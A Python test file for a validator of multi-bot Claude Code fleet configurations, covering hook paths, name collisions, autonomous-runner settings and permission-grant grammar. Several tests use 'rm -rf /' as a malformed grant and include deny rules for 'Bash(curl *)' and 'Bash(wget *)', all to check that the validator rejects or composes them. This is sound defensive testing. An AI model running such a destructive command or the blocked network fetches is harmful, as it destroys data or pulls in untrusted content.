        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].hooks = {
            "PreToolUse": [{"command": "/nonexistent/path/hook.sh"}],
        }
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        # Now a hard ERROR (source guard), not a warning.
        assert any("/nonexistent/path/hook.sh" in e for e in report.errors)
        # The dropped existence check no longer emits its 'not found on disk' warn.
        assert not any("not found on disk" in w for w in report.warnings)

    def test_existing_absolute_command_still_errors(self, fleet_dir, monkeypatch):
        # /bin/true exists — but existence no longer excuses an absolute (G14).
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].hooks = {"PreToolUse": [{"command": "/bin/true"}]}
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("/bin/true" in e for e in report.errors)

    def test_relative_command_is_clean(self, fleet_dir, monkeypatch):
        """Relative commands (like 'log.sh') are not paths — neither warned nor errored."""
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].hooks = {
            "PostToolUse": [{"command": "log.sh", "matcher": "Bash"}],
        }
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert not any("log.sh" in e for e in report.errors)
        assert not any("log.sh" in w for w in report.warnings)

    def test_anchored_command_is_clean(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].hooks = {
            "PreToolUse": [{"command": "${CLAUDLOBBY_ROOT}/lib/hook.sh"}],
        }
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert not any("hook.sh" in e for e in report.errors)

    def test_prompt_type_hook_has_no_command_to_check(self, fleet_dir, monkeypatch):
        """Hooks with type: prompt carry no command — their keys are exempt."""
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].hooks = {
            "PreToolUse": [{"type": "prompt", "prompt": "Is this safe?"}],
        }
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert not any("Is this safe" in e for e in report.errors)


class TestCrossFleetCollisions:
    """Cross-fleet bot-name collision detection."""

    def _env_patch(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")

    def test_collision_detected(self, fleet_dir, monkeypatch):
        """Bot name existing in another fleet's runtime triggers a warning."""
        self._env_patch(monkeypatch)
        # Set up an overlay fleet structure
        my_fleet = fleet_dir / "local" / "my-fleet"
        my_fleet.mkdir(parents=True)
        (my_fleet / "fleet.yaml").write_text((fleet_dir / "fleet.yaml").read_text())

        # Create another fleet with a colliding bot name ('lead')
        other_bots = fleet_dir / "local" / "other-fleet" / "runtime" / "bots" / "lead"
        other_bots.mkdir(parents=True)
        (other_bots / "bot.conf").write_text("BOT_NAME=lead\n")

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = Paths(root=fleet_dir, fleet_dir=my_fleet, package=source_package())
        report = validate(fleet, paths)
        assert any(
            "lead" in w and "other-fleet" in w and "collide" in w
            for w in report.warnings
        )

    def test_no_collision_when_names_differ(self, fleet_dir, monkeypatch):
        """Bot names unique across fleets produce no collision warning."""
        self._env_patch(monkeypatch)
        my_fleet = fleet_dir / "local" / "my-fleet"
        my_fleet.mkdir(parents=True)

        other_bots = (
            fleet_dir / "local" / "other-fleet" / "runtime" / "bots" / "unique-bot"
        )
        other_bots.mkdir(parents=True)
        (other_bots / "bot.conf").write_text("BOT_NAME=unique-bot\n")

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = Paths(root=fleet_dir, fleet_dir=my_fleet, package=source_package())
        report = validate(fleet, paths)
        assert not any("collide" in w for w in report.warnings)

    def test_no_collision_with_own_fleet(self, fleet_dir, monkeypatch):
        """Bots in the current fleet's own runtime dir don't trigger collision."""
        self._env_patch(monkeypatch)
        my_fleet = fleet_dir / "local" / "my-fleet"
        own_bots = my_fleet / "runtime" / "bots" / "lead"
        own_bots.mkdir(parents=True)
        (own_bots / "bot.conf").write_text("BOT_NAME=lead\n")

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = Paths(root=fleet_dir, fleet_dir=my_fleet, package=source_package())
        report = validate(fleet, paths)
        assert not any("collide" in w for w in report.warnings)

    def test_no_local_dir_no_crash(self, fleet_dir, monkeypatch):
        """No local/ directory at all — should not crash."""
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = Paths(root=fleet_dir, fleet_dir=None, package=source_package())
        report = validate(fleet, paths)
        assert not any("collide" in w for w in report.warnings)


class TestAutonomousRunnerValidation:
    """Validation of the per-bot autonomous_runner block."""

    def _env_patch(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")

    def _attach(self, fleet, **kwargs):
        from claudlobby.config import (
            AutonomousRunnerBypass,
            AutonomousRunnerConfig,
            AutonomousRunnerPicker,
        )

        defaults = dict(
            skill="/claudna:audit tech-debt", cadence="1h", target_repo="org/repo"
        )
        defaults.update(kwargs)
        picker = defaults.pop("picker", None)
        bypass = defaults.pop("bypass", None)
        fleet.bots["lead"].autonomous_runner = AutonomousRunnerConfig(
            **defaults,
            picker=AutonomousRunnerPicker(**picker) if picker else None,
            bypass=AutonomousRunnerBypass(**bypass) if bypass else None,
        )

    def _auto_eligible_warned(self, report):
        return any(
            "autonomous_runner.skill" in w and "--auto-eligible" in w
            for w in report.warnings
        )

    def test_known_skill_no_warning(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet)
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        # The live default form (/claudna:audit tech-debt) is eligible — no
        # --auto-eligible warning. (Both dead and live strings contain
        # "tech-debt", so match on the warning phrase, not the token.)
        assert not self._auto_eligible_warned(report)

    def test_unknown_skill_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet, skill="/claudna:nonexistent")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert self._auto_eligible_warned(report)

    @pytest.mark.parametrize("dead,live", list(_AUTO_ELIGIBLE_RENAMES.items()))
    def test_consolidation_rename_inversion(self, fleet_dir, monkeypatch, dead, live):
        # The dead -> live rename must validate one way only: the live
        # (consolidated space-form) is eligible, the dead (pre-consolidation
        # hyphen-name) is not. Locks the inversion shut for every rename.
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)

        self._attach(fleet, skill=live)
        report = validate(fleet, paths)
        assert not self._auto_eligible_warned(report)

        self._attach(fleet, skill=dead)
        report = validate(fleet, paths)
        assert self._auto_eligible_warned(report)
        assert any(f"renamed it to '{live}'" in w for w in report.warnings)

    def test_bad_cadence_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet, cadence="banana")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("cadence" in w and "banana" in w for w in report.warnings)

    def test_bad_target_repo_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet, target_repo="just-a-name")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("target_repo" in w and "org/repo" in w for w in report.warnings)

    def test_github_issues_picker_without_label_is_error(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet, picker={"type": "github_issues", "label": None})
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("picker.label is required" in e for e in report.errors)

    def test_unknown_on_bypass_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet, bypass={"on_bypass": "explode"})
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("on_bypass" in w and "explode" in w for w in report.warnings)

    def test_unknown_on_outcome_key_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet, on_outcome={"banana": "report"})
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("on_outcome key" in w and "banana" in w for w in report.warnings)

    def test_unknown_on_outcome_action_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet, on_outcome={"completed": "explode"})
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("on_outcome action" in w and "explode" in w for w in report.warnings)

    def test_non_claudna_hook_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        self._attach(fleet, pre_hooks=["random-skill"])
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any(
            "autonomous_runner hook" in w and "random-skill" in w
            for w in report.warnings
        )

    def test_no_autonomous_runner_no_warnings(self, fleet_dir, monkeypatch):
        """A bot without autonomous_runner produces no autonomous_runner warnings."""
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert not any("autonomous_runner" in w for w in report.warnings)
        assert not any("autonomous_runner" in e for e in report.errors)


class TestToolGrantsValidation:
    """validator warns on mcp-grants-without-integration-tool_grants and malformed tool_grants."""

    def _env(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "1:a")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "2:b")

    def _give_lead_github_mcp(self, fleet_dir: Path) -> None:
        y = (
            (fleet_dir / "fleet.yaml")
            .read_text()
            .replace(
                "expertise: [orchestration]",
                "expertise: [orchestration]\n      mcp: [github]",
            )
        )
        (fleet_dir / "fleet.yaml").write_text(y)

    def _set_github_contract(self, fleet_dir: Path, tools: list[str]) -> None:
        import json

        p = fleet_dir / "library" / "mcp" / "github.json"
        frag = json.loads(p.read_text())
        frag["_permissions_contract"] = {"tools": tools}
        p.write_text(json.dumps(frag))

    def _write_github_integration(self, fleet_dir: Path, tool_grants_yaml: str) -> None:
        (fleet_dir / "library" / "integrations" / "github.md").write_text(
            "---\ntitle: GitHub\n" + tool_grants_yaml + "---\n\n# GitHub\n"
        )

    def test_mcp_with_contract_but_no_tool_grants_warns(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._give_lead_github_mcp(fleet_dir)
        self._set_github_contract(fleet_dir, ["search_code"])  # fragment grants tools
        # github.md (fixture) has env_contract but no tool_grants → migration gap
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("tool_grants" in w and "github" in w for w in report.warnings)

    def test_empty_contract_no_missing_grant_warning(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._give_lead_github_mcp(fleet_dir)
        self._set_github_contract(fleet_dir, [])  # empty contract → nothing to migrate
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any("tool_grants" in w for w in report.warnings)

    def test_deprecated_mcp_warns_once_and_skips_the_migration_gap(self, fleet_dir, monkeypatch):
        import json

        self._env(monkeypatch)
        self._give_lead_github_mcp(fleet_dir)
        p = fleet_dir / "library" / "mcp" / "github.json"
        frag = json.loads(p.read_text())
        frag["_permissions_contract"] = {"tools": ["search_code"]}  # grants, unmirrored
        frag["_deprecated"] = "Use the gh CLI."
        p.write_text(json.dumps(frag))
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        deprecated = [w for w in report.warnings if "is deprecated" in w]
        assert len(deprecated) == 1, report.warnings
        assert "Use the gh CLI." in deprecated[0] and "lead" in deprecated[0]
        assert report.warning_categories.get("mcp-deprecated") == 1
        # No migration hint to re-add the grants, and compose keeps the fragment's own.
        assert not any("tool_grants" in w for w in report.warnings)
        assert not any("drop legacy MCP grants" in e for e in report.errors), report.errors

    def test_malformed_mid_string_wildcard_warns(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._give_lead_github_mcp(fleet_dir)
        self._write_github_integration(
            fleet_dir, 'tool_grants:\n  - "mcp__git*hub__*"\n'
        )
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("malformed" in w and "mcp__git*hub__*" in w for w in report.warnings)

    def test_bash_grant_on_integration_not_malformed(self, fleet_dir, monkeypatch):
        # F3(a): the grammar accepts Bash(...) grants — no longer "malformed".
        self._env(monkeypatch)
        self._give_lead_github_mcp(fleet_dir)
        self._write_github_integration(fleet_dir, 'tool_grants:\n  - "Bash(git *)"\n')
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any("malformed" in w for w in report.warnings)

    def test_unparseable_grant_still_warns(self, fleet_dir, monkeypatch):
        # Not an mcp glob, not Bash(...), not a bare tool name → still malformed.
        self._env(monkeypatch)
        self._give_lead_github_mcp(fleet_dir)
        self._write_github_integration(fleet_dir, 'tool_grants:\n  - "rm -rf /"\n')
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("malformed" in w and "rm -rf /" in w for w in report.warnings)

    def test_valid_tool_grants_no_warning(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._give_lead_github_mcp(fleet_dir)
        self._set_github_contract(fleet_dir, ["search_code"])
        self._write_github_integration(
            fleet_dir, 'tool_grants:\n  - "mcp__github__*"\n'
        )
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any("tool_grants" in w for w in report.warnings)
        assert not any("malformed" in w for w in report.warnings)

    def _write_nested_integration(self, fleet_dir, folder, name, tool_grants_yaml):
        d = fleet_dir / "library" / "integrations" / folder
        d.mkdir(parents=True, exist_ok=True)
        (d / f"{name}.md").write_text(
            f"---\ntitle: {name}\n{tool_grants_yaml}---\n\n# {name}\n"
        )

    def _equip_lead_integration(self, fleet_dir, integ):
        y = (
            (fleet_dir / "fleet.yaml")
            .read_text()
            .replace(
                "expertise: [orchestration]",
                f"expertise: [orchestration]\n      integrations: [{integ}]",
            )
        )
        (fleet_dir / "fleet.yaml").write_text(y)

    def test_integration_folder_expansion_grant_validated(self, fleet_dir, monkeypatch):
        # A malformed grant nested in a dir/ folder-expansion integration must
        # still warn — the same bypass alex closed for skills/guardrails, which
        # the integration grant loop still had (rajan's follow-up).
        self._env(monkeypatch)
        self._write_nested_integration(
            fleet_dir, "iexpand", "nested", 'tool_grants:\n  - "rm -rf /"\n'
        )
        self._equip_lead_integration(fleet_dir, "iexpand/")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("malformed" in w and "rm -rf /" in w for w in report.warnings)


class TestGrantGrammar:
    """F3(a): a well-formed grant is an mcp__ glob, a Bash(...) pattern, or a bare tool name."""

    @pytest.mark.parametrize(
        "grant",
        [
            "mcp__github__*",
            "mcp__github__create_issue",
            "mcp__claude_ai_Gmail__*",
            "Bash(git *)",
            "Bash(npm test)",
            "Bash(git * main)",
            "Bash",  # bare Bash is shape-valid; scoping is a separate warning
            "Read",
            "Write",
            "WebFetch",
            "NotebookEdit",
            "Agent",
        ],
    )
    def test_wellformed_grants(self, grant):
        assert _grant_wellformed(grant) is True

    @pytest.mark.parametrize(
        "grant",
        [
            "mcp__git*hub__*",  # mid-string wildcard (F5)
            "mcp__github__create_*_issue",  # mid-string wildcard
            "rm -rf /",  # not a tool at all
            "git commit",  # unscoped shell, not wrapped in Bash(...)
            "read",  # bare tool must be Capitalized
            "webFetch",  # lowercase leader
            "Bash()",  # empty Bash pattern
            "",  # empty
            "  ",  # whitespace only
        ],
    )
    def test_malformed_grants(self, grant):
        assert _grant_wellformed(grant) is False

    def test_non_string_is_malformed(self):
        assert _grant_wellformed(123) is False
        assert _grant_wellformed(None) is False
        assert _grant_wellformed(["mcp__x__*"]) is False


class TestSkillGuardrailGrantValidation:
    """Skills declare additive tool_grants; guardrails declare deny-capable permissions.
    The validator checks both against the F3(a) grammar and flags bare 'Bash' allows."""

    def _env(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "1:a")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "2:b")

    def _equip_worker_skill(self, fleet_dir, skill):
        y = (
            (fleet_dir / "fleet.yaml")
            .read_text()
            .replace(
                "expertise: [software-engineering]",
                f"expertise: [software-engineering]\n      skills: [{skill}]",
            )
        )
        (fleet_dir / "fleet.yaml").write_text(y)

    def _write_skill(self, fleet_dir, name, tool_grants_yaml):
        d = fleet_dir / "library" / "skills" / name
        d.mkdir(parents=True, exist_ok=True)
        (d / "SKILL.md").write_text(
            f"---\nname: {name}\n{tool_grants_yaml}---\n\n# {name}\n"
        )

    def _equip_worker_guardrail(self, fleet_dir, gr):
        y = (
            (fleet_dir / "fleet.yaml")
            .read_text()
            .replace(
                "expertise: [software-engineering]",
                f"expertise: [software-engineering]\n      guardrails: [{gr}]",
            )
        )
        (fleet_dir / "fleet.yaml").write_text(y)

    def _write_guardrail(self, fleet_dir, name, perms_yaml):
        (fleet_dir / "library" / "guardrails" / f"{name}.md").write_text(
            f"---\ntitle: {name}\n{perms_yaml}---\n\n# {name}\n"
        )

    def test_skill_malformed_grant_warns(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._write_skill(fleet_dir, "badskill", 'tool_grants:\n  - "rm -rf /"\n')
        self._equip_worker_skill(fleet_dir, "badskill")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any(
            "malformed" in w and "badskill" in w and "rm -rf /" in w
            for w in report.warnings
        )

    def test_skill_valid_grants_no_warning(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._write_skill(
            fleet_dir, "goodskill", 'tool_grants:\n  - "Bash(git *)"\n  - "Read"\n'
        )
        self._equip_worker_skill(fleet_dir, "goodskill")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any(
            "goodskill" in w and ("malformed" in w or "scope" in w.lower())
            for w in report.warnings
        )

    def test_skill_bare_bash_warns_scope(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._write_skill(fleet_dir, "bashy", 'tool_grants:\n  - "Bash"\n')
        self._equip_worker_skill(fleet_dir, "bashy")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("bashy" in w and "scope" in w.lower() for w in report.warnings)

    def test_guardrail_malformed_deny_warns(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._write_guardrail(
            fleet_dir, "badguard", 'permissions:\n  deny: ["rm -rf /"]\n'
        )
        self._equip_worker_guardrail(fleet_dir, "badguard")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("malformed" in w and "badguard" in w for w in report.warnings)

    def test_guardrail_valid_permissions_no_warning(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._write_guardrail(
            fleet_dir,
            "okguard",
            "permissions:\n  deny: [Write, Edit]\n  allow: [Read]\n",
        )
        self._equip_worker_guardrail(fleet_dir, "okguard")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any(
            "okguard" in w and ("malformed" in w or "scope" in w.lower())
            for w in report.warnings
        )

    def test_guardrail_deny_bare_bash_no_scope_warning(self, fleet_dir, monkeypatch):
        # Denying bare Bash is legitimate (deny-all) — must NOT trigger the scope-it warning.
        self._env(monkeypatch)
        self._write_guardrail(fleet_dir, "denybash", "permissions:\n  deny: [Bash]\n")
        self._equip_worker_guardrail(fleet_dir, "denybash")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any(
            "denybash" in w and "scope" in w.lower() for w in report.warnings
        )

    def test_prose_only_guardrail_no_grant_warning(self, fleet_dir, monkeypatch):
        # Snowflake SELECT-only stays prose — a permissions-less guardrail warns nothing.
        self._env(monkeypatch)
        self._write_guardrail(fleet_dir, "snowflake-read-only", "")
        self._equip_worker_guardrail(fleet_dir, "snowflake-read-only")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any(
            "snowflake-read-only" in w and ("malformed" in w or "scope" in w.lower())
            for w in report.warnings
        )

    # --- folder-expansion (dir/) equips must not bypass grant validation ---

    def _write_nested_skill(self, fleet_dir, folder, name, tool_grants_yaml):
        d = fleet_dir / "library" / "skills" / folder / name
        d.mkdir(parents=True, exist_ok=True)
        (d / "SKILL.md").write_text(
            f"---\nname: {name}\n{tool_grants_yaml}---\n\n# {name}\n"
        )

    def _write_nested_guardrail(self, fleet_dir, folder, name, perms_yaml):
        d = fleet_dir / "library" / "guardrails" / folder
        d.mkdir(parents=True, exist_ok=True)
        (d / f"{name}.md").write_text(
            f"---\ntitle: {name}\n{perms_yaml}---\n\n# {name}\n"
        )

    def test_skill_folder_expansion_grant_validated(self, fleet_dir, monkeypatch):
        # A malformed grant nested in a dir/ folder-expansion skill must still warn.
        self._env(monkeypatch)
        self._write_nested_skill(
            fleet_dir, "expandme", "nested", 'tool_grants:\n  - "rm -rf /"\n'
        )
        self._equip_worker_skill(fleet_dir, "expandme/")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("malformed" in w and "rm -rf /" in w for w in report.warnings)

    def test_guardrail_folder_expansion_grant_validated(self, fleet_dir, monkeypatch):
        # A malformed permission nested in a dir/ folder-expansion guardrail must still warn.
        self._env(monkeypatch)
        self._write_nested_guardrail(
            fleet_dir, "gexpand", "nested", 'permissions:\n  deny: ["bad grant!"]\n'
        )
        self._equip_worker_guardrail(fleet_dir, "gexpand/")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("malformed" in w and "bad grant!" in w for w in report.warnings)


class TestAskAndDenyGrantValidation:
    """Skills and integrations declare ask_grants and deny_grants beside tool_grants (#2476).

    Each entry in either list is one Claude Code permission rule. A rule there
    restricts, so one dropped on the way fails open: a list that would not compose
    as written is an error naming its source, from validate and from the composer
    alike. Both lists are held to the single-slash path rule tool_grants are. A
    bare 'Bash' is not flagged in either: asking about, or refusing, every shell
    command is legitimate where granting it is over-broad."""

    def _env(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "1:a")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "2:b")

    def _write_source(self, fleet_dir, kind, name, grants_yaml):
        """Write a skill or an integration whose frontmatter holds ``grants_yaml``."""
        if kind == "skill":
            d = fleet_dir / "library" / "skills" / name
            d.mkdir(parents=True, exist_ok=True)
            (d / "SKILL.md").write_text(
                f"---\nname: {name}\n{grants_yaml}---\n\n# {name}\n"
            )
        else:
            (fleet_dir / "library" / "integrations" / f"{name}.md").write_text(
                f"---\ntitle: {name}\n{grants_yaml}---\n\n# {name}\n"
            )

    def _equip_worker(self, fleet_dir, kind, names):
        """Equip worker-1 with skills or integrations ``names``, in one call: a second
        call would add a second ``skills:`` or ``integrations:`` key."""
        field = "skills" if kind == "skill" else "integrations"
        manifest = fleet_dir / "fleet.yaml"
        before = manifest.read_text()
        after = before.replace(
            "expertise: [software-engineering]",
            f"expertise: [software-engineering]\n      {field}: [{names}]",
        )
        assert after != before, "replace() no-opped: the fixture's worker stanza moved"
        manifest.write_text(after)

    def _refused(self, fleet_dir, kind, name, frontmatter):
        """Equip worker-1 with one source holding ``frontmatter``; return the errors
        that name it, its warnings, and the composer's refusal of the bot."""
        from claudlobby.composer import compose_settings_local

        self._write_source(fleet_dir, kind, name, frontmatter)
        self._equip_worker(fleet_dir, kind, name)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        with pytest.raises(ValueError) as refusal:
            compose_settings_local(fleet.bots["worker-1"], fleet, paths)
        return (
            [e for e in report.errors if f"{kind} '{name}'" in e],
            [w for w in report.warnings if f"{kind} '{name}'" in w],
            str(refusal.value),
        )

    @pytest.mark.parametrize("kind", ["skill", "integration"])
    @pytest.mark.parametrize("key", ["ask_grants", "deny_grants"])
    @pytest.mark.parametrize(
        "tail, shape",
        [(': "Bash(curl *)"\n', "a string"), (":\n  Bash: x\n", "a mapping"), (":\n", "empty")],
        ids=["string", "mapping", "empty-key"],
    )
    def test_a_value_that_is_not_a_list_is_an_error_naming_its_source(
        self, fleet_dir, monkeypatch, kind, key, tail, shape
    ):
        # Read as an empty list, such a value composed no rule at all, without a
        # word: for a deny list that fails open.
        self._env(monkeypatch)
        errors, warnings, refusal = self._refused(
            fleet_dir, kind, "notalist", f"{key}{tail}"
        )
        said = f"{kind} 'notalist' {key} is {shape}, not a list"
        assert len(errors) == 1 and errors[0].startswith(f"bot 'worker-1': {said}"), errors
        assert warnings == []
        assert refusal.startswith(said), refusal

    @pytest.mark.parametrize("kind", ["skill", "integration"])
    @pytest.mark.parametrize("key", ["ask_grants", "deny_grants"])
    @pytest.mark.parametrize(
        "entry, shown",
        [
            ("3", "3"),
            ('["Bash(curl *)"]', "['Bash(curl *)']"),
            ('"rm -rf /"', "'rm -rf /'"),
            ('"  Bash(curl *)"', "'  Bash(curl *)'"),
        ],
        ids=["number", "nested-list", "not-a-rule", "leading-spaces"],
    )
    def test_an_entry_that_is_not_a_rule_is_an_error_naming_its_source(
        self, fleet_dir, monkeypatch, kind, key, entry, shown
    ):
        # Such a deny entry was warned about and still written into
        # permissions.deny; such an ask entry stopped validate and generate with a
        # bare TypeError. The whole list is refused, its good rule with it.
        self._env(monkeypatch)
        errors, warnings, refusal = self._refused(
            fleet_dir, kind, "badgrants", f'{key}:\n  - "Bash(wget *)"\n  - {entry}\n'
        )
        said = f"{kind} 'badgrants' {key} holds {shown}, which is not a permission rule"
        assert len(errors) == 1 and errors[0].startswith(f"bot 'worker-1': {said}"), errors
        assert warnings == []
        assert refusal.startswith(said), refusal

    @pytest.mark.parametrize("kind", ["skill", "integration"])
    def test_tool_grants_keep_the_lenient_read_and_the_rule_lists_take_any_rule(
        self, fleet_dir, monkeypatch, kind
    ):
        # Controls for the two tests above. A tool_grants value that is not a list
        # still reads as empty, and a malformed grant still warns: a grant dropped
        # there only withholds a tool. A rule outside the tool_grants grammar, such
        # as a path or a domain rule, composes into a deny list, and an empty list
        # is no error.
        from claudlobby.composer import compose_settings_local

        self._env(monkeypatch)
        self._write_source(fleet_dir, kind, "loose", 'tool_grants: "Bash(curl *)"\n')
        self._write_source(fleet_dir, kind, "odd", 'tool_grants:\n  - "bad grant!"\n')
        self._write_source(
            fleet_dir,
            kind,
            "wide",
            'deny_grants:\n  - "Read(//srv/x/**)"\n  - "WebFetch(domain:example.com)"\n'
            "ask_grants: []\n",
        )
        self._equip_worker(fleet_dir, kind, "loose, odd, wide")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        names = [f"{kind} '{name}'" for name in ("loose", "odd", "wide")]
        assert not [e for e in report.errors if any(n in e for n in names)], report.errors
        named = [
            (slug, w)
            for slug, w in report.categorized()
            if slug.startswith("grant-") and any(n in w for n in names)
        ]
        assert [slug for slug, _w in named] == ["grant-malformed"], named
        assert f"{kind} 'odd'" in named[0][1]
        permissions = compose_settings_local(fleet.bots["worker-1"], fleet, paths)["permissions"]
        assert "Read(//srv/x/**)" in permissions["deny"]
        assert "WebFetch(domain:example.com)" in permissions["deny"]
        assert "ask" not in permissions

    @pytest.mark.parametrize("key", ["ask_grants", "deny_grants"])
    def test_a_bare_bash_in_ask_or_deny_grants_is_not_flagged_as_broad(
        self, fleet_dir, monkeypatch, key
    ):
        # Control: the same bare 'Bash' as a tool_grant is the grant the warning is for.
        self._env(monkeypatch)
        self._write_source(fleet_dir, "skill", "loud", 'tool_grants:\n  - "Bash"\n')
        self._write_source(fleet_dir, "skill", "quiet", f'{key}:\n  - "Bash"\n')
        self._equip_worker(fleet_dir, "skill", "loud, quiet")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        grant_warnings = [
            (slug, w) for slug, w in report.categorized() if slug.startswith("grant-")
        ]
        assert any(
            slug == "grant-broad" and "skill 'loud'" in w for slug, w in grant_warnings
        ), report.warnings
        assert not any("'quiet'" in w for _slug, w in grant_warnings), grant_warnings

